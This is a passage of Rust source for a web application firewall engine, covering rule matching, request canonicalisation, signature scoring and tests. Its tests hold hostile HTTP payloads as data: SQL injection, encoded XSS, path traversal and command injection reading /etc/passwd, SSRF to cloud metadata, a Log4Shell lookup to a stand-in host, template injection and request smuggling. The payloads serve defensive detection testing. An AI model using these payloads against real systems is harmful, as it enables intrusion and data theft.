                ClauseOp::InCidr(cidr) => {
                    if c.field == "ip.src" {
                        cidr.contains(client_ip)
                    } else {
                        false
                    }
                }
                other => {
                    let field_val = match c.field.as_str() {
                        "http.path" => req.path.as_str(),
                        "http.method" => req.method.as_str(),
                        "http.query" => req.query.as_str(),
                        "http.host" => req.host().unwrap_or(""),
                        "http.ua" => req.user_agent().unwrap_or(""),
                        f if f.starts_with("http.header.") => {
                            req.header(&f["http.header.".len()..]).unwrap_or("")
                        }
                        "ip.src" => "",
                        _ => "",
                    };
                    let ip_string;
                    let val = if c.field == "ip.src" {
                        ip_string = client_ip.to_string();
                        ip_string.as_str()
                    } else {
                        field_val
                    };
                    match other {
                        ClauseOp::Eq(v) => val == v,
                        ClauseOp::Neq(v) => val != v,
                        ClauseOp::Contains(v) => val.contains(v.as_str()),
                        ClauseOp::StartsWith(v) => val.starts_with(v.as_str()),
                        ClauseOp::InCidr(_) => unreachable!(),
                    }
                }
            };
            let effective = if c.negated { !hit } else { hit };
            if !effective {
                return false;
            }
        }
        true
    }
}

// =========================================================================
// 4. Unified WAF Engine
// =========================================================================

pub struct WafStatsSnapshot {
    pub inspected: u64,
    pub fast_path_clean: u64,
    pub blocked: u64,
    pub challenged: u64,
    pub monitored: u64,
}

pub struct WafEngine {
    mode: std::sync::RwLock<WafMode>,
    custom_rules: std::sync::RwLock<Vec<CustomRule>>,
    inspected: AtomicU64,
    fast_path_clean: AtomicU64,
    blocked: AtomicU64,
    challenged: AtomicU64,
    monitored: AtomicU64,
}

impl WafEngine {
    pub fn new(mode: WafMode) -> Self {
        Self {
            mode: std::sync::RwLock::new(mode),
            custom_rules: std::sync::RwLock::new(Vec::new()),
            inspected: AtomicU64::new(0),
            fast_path_clean: AtomicU64::new(0),
            blocked: AtomicU64::new(0),
            challenged: AtomicU64::new(0),
            monitored: AtomicU64::new(0),
        }
    }

    pub fn set_mode(&self, mode: WafMode) {
        *self.mode.write().unwrap() = mode;
    }

    pub fn mode(&self) -> WafMode {
        *self.mode.read().unwrap()
    }

    pub fn add_custom_rule(&self, rule: CustomRule) {
        self.custom_rules.write().unwrap().push(rule);
    }

    pub fn inspect(&self, req: &HttpRequest, client_ip: IpAddr) -> WafVerdict {
        self.inspected.fetch_add(1, Ordering::Relaxed);
        let mode = self.mode();

        // 1) Custom DSL rules first (can explicitly Allow, Challenge, or Block)
        {
            let rules = self.custom_rules.read().unwrap();
            for rule in rules.iter() {
                if rule.matches(req, client_ip) {
                    let effective_action = match (mode, rule.action) {
                        (WafMode::Monitor, WafAction::Block | WafAction::Challenge) => {
                            self.monitored.fetch_add(1, Ordering::Relaxed);
                            WafAction::LogOnly
                        }
                        (_, WafAction::Block) => {
                            self.blocked.fetch_add(1, Ordering::Relaxed);
                            WafAction::Block
                        }
                        (_, WafAction::Challenge) => {
                            self.challenged.fetch_add(1, Ordering::Relaxed);
                            WafAction::Challenge
                        }
                        (_, a) => a,
                    };
                    return WafVerdict {
                        action: effective_action,
                        total_score: if rule.action == WafAction::Block { 100 } else { 0 },
                        fast_path_bypassed: false,
                        matches: vec![WafMatch {
                            rule_id: rule.id.clone(),
                            category: WafCategory::CustomRule,
                            score: 100,
                            detail: format!("matched custom rule {}", rule.id),
                        }],
                    };
                }
            }
        }

        // 2) AVX2 Fast-Path Screen: if target, body, and inspected headers have
        //    ZERO AVX2 trigger bytes AND no ".." / metadata IP / SQL keywords,
        //    bypass deep multi-pass decoding immediately!
        let mut needs_deep_scan = waf_first_trigger(req.raw_target.as_bytes()).is_some()
            || (!req.body.is_empty() && waf_first_trigger(&req.body).is_some())
            || req.raw_target.contains("..")
            || req.raw_target.contains("&#")
            || req.raw_target.contains("__")
            || req.raw_target.contains("169.254.169.254")
            || !req.query.is_empty()
            || !req.body.is_empty();

        if !needs_deep_scan {
            for (k, v) in &req.headers {
                if matches!(
                    k.as_str(),
                    "user-agent" | "referer" | "x-forwarded-for" | "x-api-key" | "cookie" | "host"
                ) && (waf_first_trigger(v.as_bytes()).is_some() || v.contains("169.254.169.254"))
                {
                    needs_deep_scan = true;
                    break;
                }
            }
        }

        if !needs_deep_scan {
            self.fast_path_clean.fetch_add(1, Ordering::Relaxed);
            return WafVerdict {
                action: WafAction::Allow,
                total_score: 0,
                fast_path_bypassed: true,
                matches: Vec::new(),
            };
        }

        // 3) Multi-pass canonicalization + OWASP signature evaluation across
        //    target, body, and high-risk headers.
        let mut matches = Vec::new();
        let mut total_score = 0u32;

        let mut scan_surface = |label: &str, raw: &[u8]| {
            if raw.is_empty() {
                return;
            }
            let (canon1, canon2, saw_null, decode_rounds) = canonicalize_for_waf_detailed(raw);
            if saw_null {
                total_score += 75;
                matches.push(WafMatch {
                    rule_id: "AEGIS-NULL-001".to_string(),
                    category: WafCategory::PathTraversal,
                    score: 75,
                    detail: format!("null byte injection in {label}"),
                });
            }
            if decode_rounds >= 4 && !matches.iter().any(|m| m.rule_id == "AEGIS-OBF-001") {
                total_score += 55;
                matches.push(WafMatch {
                    rule_id: "AEGIS-OBF-001".to_string(),
                    category: WafCategory::ProtocolSmuggling,
                    score: 55,
                    detail: format!("excessive multi-layer encoding ({decode_rounds} rounds) in {label}"),
                });
            } else if decode_rounds >= 3 && !matches.iter().any(|m| m.rule_id == "AEGIS-OBF-002") {
                total_score += 25;
                matches.push(WafMatch {
                    rule_id: "AEGIS-OBF-002".to_string(),
                    category: WafCategory::ProtocolSmuggling,
                    score: 25,
                    detail: format!("triple-layer encoding ({decode_rounds} rounds) in {label}"),
                });
            }
            for rule in OWASP_RULES {
                if canon1.contains(rule.pattern) || (!canon2.is_empty() && canon2.contains(rule.pattern)) {
                    // Avoid duplicate firing of the same rule ID on one request
                    if !matches.iter().any(|m| m.rule_id == rule.id) {
                        total_score += rule.score;
                        matches.push(WafMatch {
                            rule_id: rule.id.to_string(),
                            category: rule.category,
                            score: rule.score,
                            detail: format!("matched '{}' in {label}", rule.pattern),
                        });
                    }
                }
            }
            if !matches.iter().any(|m| m.rule_id == "AEGIS-SQLI-TAUT") {
                if let Some(reason) = detect_sqli_tautology(&canon1)
                    .or_else(|| (!canon2.is_empty()).then(|| detect_sqli_tautology(&canon2)).flatten())
                {
                    total_score += 55;
                    matches.push(WafMatch {
                        rule_id: "AEGIS-SQLI-TAUT".to_string(),
                        category: WafCategory::SqlInjection,
                        score: 55,
                        detail: format!("{reason} in {label}"),
                    });
                }
            }
            if !matches.iter().any(|m| m.rule_id == "AEGIS-SSTI-EL") {
                if let Some(reason) = detect_el_ssti(&canon1)
                    .or_else(|| (!canon2.is_empty()).then(|| detect_el_ssti(&canon2)).flatten())
                {
                    total_score += 60;
                    matches.push(WafMatch {
                        rule_id: "AEGIS-SSTI-EL".to_string(),
                        category: WafCategory::Log4ShellSsti,
                        score: 60,
                        detail: format!("{reason} in {label}"),
                    });
                }
            }
        };

        scan_surface("uri", req.raw_target.as_bytes());
        if !req.body.is_empty() {
            scan_surface("body", &req.body);
        }
        for (k, v) in &req.headers {
            if matches!(
                k.as_str(),
                "user-agent" | "referer" | "x-forwarded-for" | "cookie" | "host" | "x-custom-input"
            ) {
                scan_surface(k, v.as_bytes());
            }
        }

        let block_threshold = match mode {
            WafMode::Paranoid => 40,
            WafMode::Enforce | WafMode::Monitor => 50,
        };

        let action = if total_score >= block_threshold {
            match mode {
                WafMode::Monitor => {
                    self.monitored.fetch_add(1, Ordering::Relaxed);
                    WafAction::LogOnly
                }
                WafMode::Enforce | WafMode::Paranoid => {
                    self.blocked.fetch_add(1, Ordering::Relaxed);
                    WafAction::Block
                }
            }
        } else {
            WafAction::Allow
        };

        WafVerdict {
            action,
            total_score,
            fast_path_bypassed: false,
            matches,
        }
    }

    pub fn stats(&self) -> WafStatsSnapshot {
        WafStatsSnapshot {
            inspected: self.inspected.load(Ordering::Relaxed),
            fast_path_clean: self.fast_path_clean.load(Ordering::Relaxed),
            blocked: self.blocked.load(Ordering::Relaxed),
            challenged: self.challenged.load(Ordering::Relaxed),
            monitored: self.monitored.load(Ordering::Relaxed),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mk_req(raw: &[u8]) -> HttpRequest {
        parse_http_request(raw).expect("valid http").0
    }

    #[test]
    fn strict_parser_blocks_http_request_smuggling() {
        // CL.TE smuggling attempt
        let cl_te = b"POST / HTTP/1.1\r\nHost: edge.local\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG";
        assert_eq!(parse_http_request(cl_te).unwrap_err(), ParseError::SmugglingClTeConflict);

        // Duplicate Content-Length
        let dup_cl = b"POST / HTTP/1.1\r\nHost: edge.local\r\nContent-Length: 4\r\nContent-Length: 8\r\n\r\n12345678";
        assert_eq!(parse_http_request(dup_cl).unwrap_err(), ParseError::DuplicateContentLength);

        // Bare LF header injection
        let bare_lf = b"GET / HTTP/1.1\r\nHost: edge.local\nX-Injected: evil\r\n\r\n";
        assert_eq!(parse_http_request(bare_lf).unwrap_err(), ParseError::BareCrOrLf);

        // Space before colon
        let bad_hdr = b"GET / HTTP/1.1\r\nHost : edge.local\r\n\r\n";
        assert_eq!(parse_http_request(bad_hdr).unwrap_err(), ParseError::InvalidHeaderSyntax);

        // Valid chunked POST parses cleanly
        let chunked = b"POST /api/data HTTP/1.1\r\nHost: edge.local\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n";
        let (req, consumed) = parse_http_request(chunked).unwrap();
        assert_eq!(req.body, b"hello");
        assert_eq!(consumed, chunked.len());
    }

    #[test]
    fn waf_catches_all_owasp_vectors_including_double_encoding_and_comments() {
        let waf = WafEngine::new(WafMode::Enforce);
        let ip = IpAddr::V4(Ipv4Addr::new(203, 0, 113, 42));

        let attacks: &[(&str, &[u8])] = &[
            ("sqli-comment-inline", b"GET /users?id=1%20UN/**/ION%20SEL/**/ECT%20password%20FROM%20users HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("sqli-comment-space", b"GET /users?id=1/**/UNION/**/SELECT/**/password HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("sqli-tautology-quote-eq", b"GET /login?u='%3D'1 HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("sqli-tautology-or-str", b"GET /login?u=1'%20OR%20'a'='a HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("sqli-tautology-spaceless", b"GET /login?u=1'or'1'='1 HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("sqli-tautology-num", b"GET /login?u=1%20or%202=2 HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("sqli-quote-comment", b"GET /login?u=admin'-- HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("xss-html-ent", b"GET /search?q=%26lt%3Bscript%26gt%3Balert(1)%26lt%3B/script%26gt%3B HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("xss-padded-num-ent", b"GET /search?q=%26%230000060%3Bscript%26%2362%3B HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("xss-ent-over-url", b"GET /search?q=%26%23x25%3B3cscript HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("double-enc-lfi", b"GET /static/%252e%252e/%252e%252e/etc/passwd HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("triple-enc-lfi", b"GET /static/%25252e%25252e%25252fetc%25252fpasswd HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("quad-enc-lfi", b"GET /static/%2525252e%2525252e%2525252fetc%2525252fpasswd HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("cmdi", b"GET /ping?host=127.0.0.1%3B%20cat%20/etc/passwd HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("ssrf-aws", b"GET /fetch?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("log4shell-ua", b"GET / HTTP/1.1\r\nHost: aegis.local\r\nUser-Agent: ${jndi:ldap://evil.test/a}\r\n\r\n"),
            ("ssti-jinja", b"POST /render HTTP/1.1\r\nHost: aegis.local\r\nContent-Length: 11\r\n\r\n{{7*7}}test"),
            ("ssti-el-math", b"GET /render?q=${7*7} HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("ssti-ruby-hash", b"GET /render?q=%23%7B7*7%7D HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("ssti-erb", b"GET /render?q=%3C%25%3D7*7%25%3E HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("ssti-python-dunder", b"GET /render?q=__class__ HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
            ("null-byte", b"GET /img.png%00.php HTTP/1.1\r\nHost: aegis.local\r\n\r\n"),
        ];

        for (name, raw) in attacks {
            let req = mk_req(raw);
            let verdict = waf.inspect(&req, ip);
            assert_eq!(verdict.action, WafAction::Block, "attack '{name}' was NOT blocked: {verdict:?}");
        }
    }

    #[test]
    fn waf_benign_requests_hit_avx2_fast_path_with_zero_false_positives() {
        let waf = WafEngine::new(WafMode::Enforce);
        let ip = IpAddr::V4(Ipv4Addr::LOCALHOST);

        let clean_get = mk_req(
            b"GET /assets/app.bundle.js HTTP/1.1\r\nHost: aegis.local\r\nUser-Agent: Mozilla/5.0\r\nAccept: application/javascript\r\n\r\n",
        );
        let v1 = waf.inspect(&clean_get, ip);
        assert_eq!(v1.action, WafAction::Allow);
        assert!(v1.fast_path_bypassed, "clean static GET must hit AVX2 fast path");

        let clean_json = mk_req(
            b"POST /api/orders HTTP/1.1\r\nHost: aegis.local\r\nContent-Type: application/json\r\nContent-Length: 38\r\n\r\n{\"symbol\":\"NVDA\",\"qty\":100,\"side\":\"B\"}",
        );
        let v2 = waf.inspect(&clean_json, ip);
        assert_eq!(v2.action, WafAction::Allow, "clean JSON POST had false positive: {v2:?}");
    }

    #[test]
    fn custom_dsl_rule_cidr_and_path_matching() {
        let waf = WafEngine::new(WafMode::Enforce);
        let rule = CustomRule::parse(
            "ADMIN-LOCKDOWN",
            "http.path starts_with \"/admin\" and not ip.src in 10.0.0.0/8 -> block",
        )
        .unwrap();
        waf.add_custom_rule(rule);

        let admin_req = mk_req(b"GET /admin/keys HTTP/1.1\r\nHost: aegis.local\r\n\r\n");
        // External IP blocked
        let ext = waf.inspect(&admin_req, IpAddr::V4(Ipv4Addr::new(203, 0, 113, 5)));
        assert_eq!(ext.action, WafAction::Block);
        assert_eq!(ext.matches[0].rule_id, "ADMIN-LOCKDOWN");

        // Internal 10.x IP allowed
        let internal = waf.inspect(&admin_req, IpAddr::V4(Ipv4Addr::new(10, 42, 0, 7)));
        assert_eq!(internal.action, WafAction::Allow);
    }
}
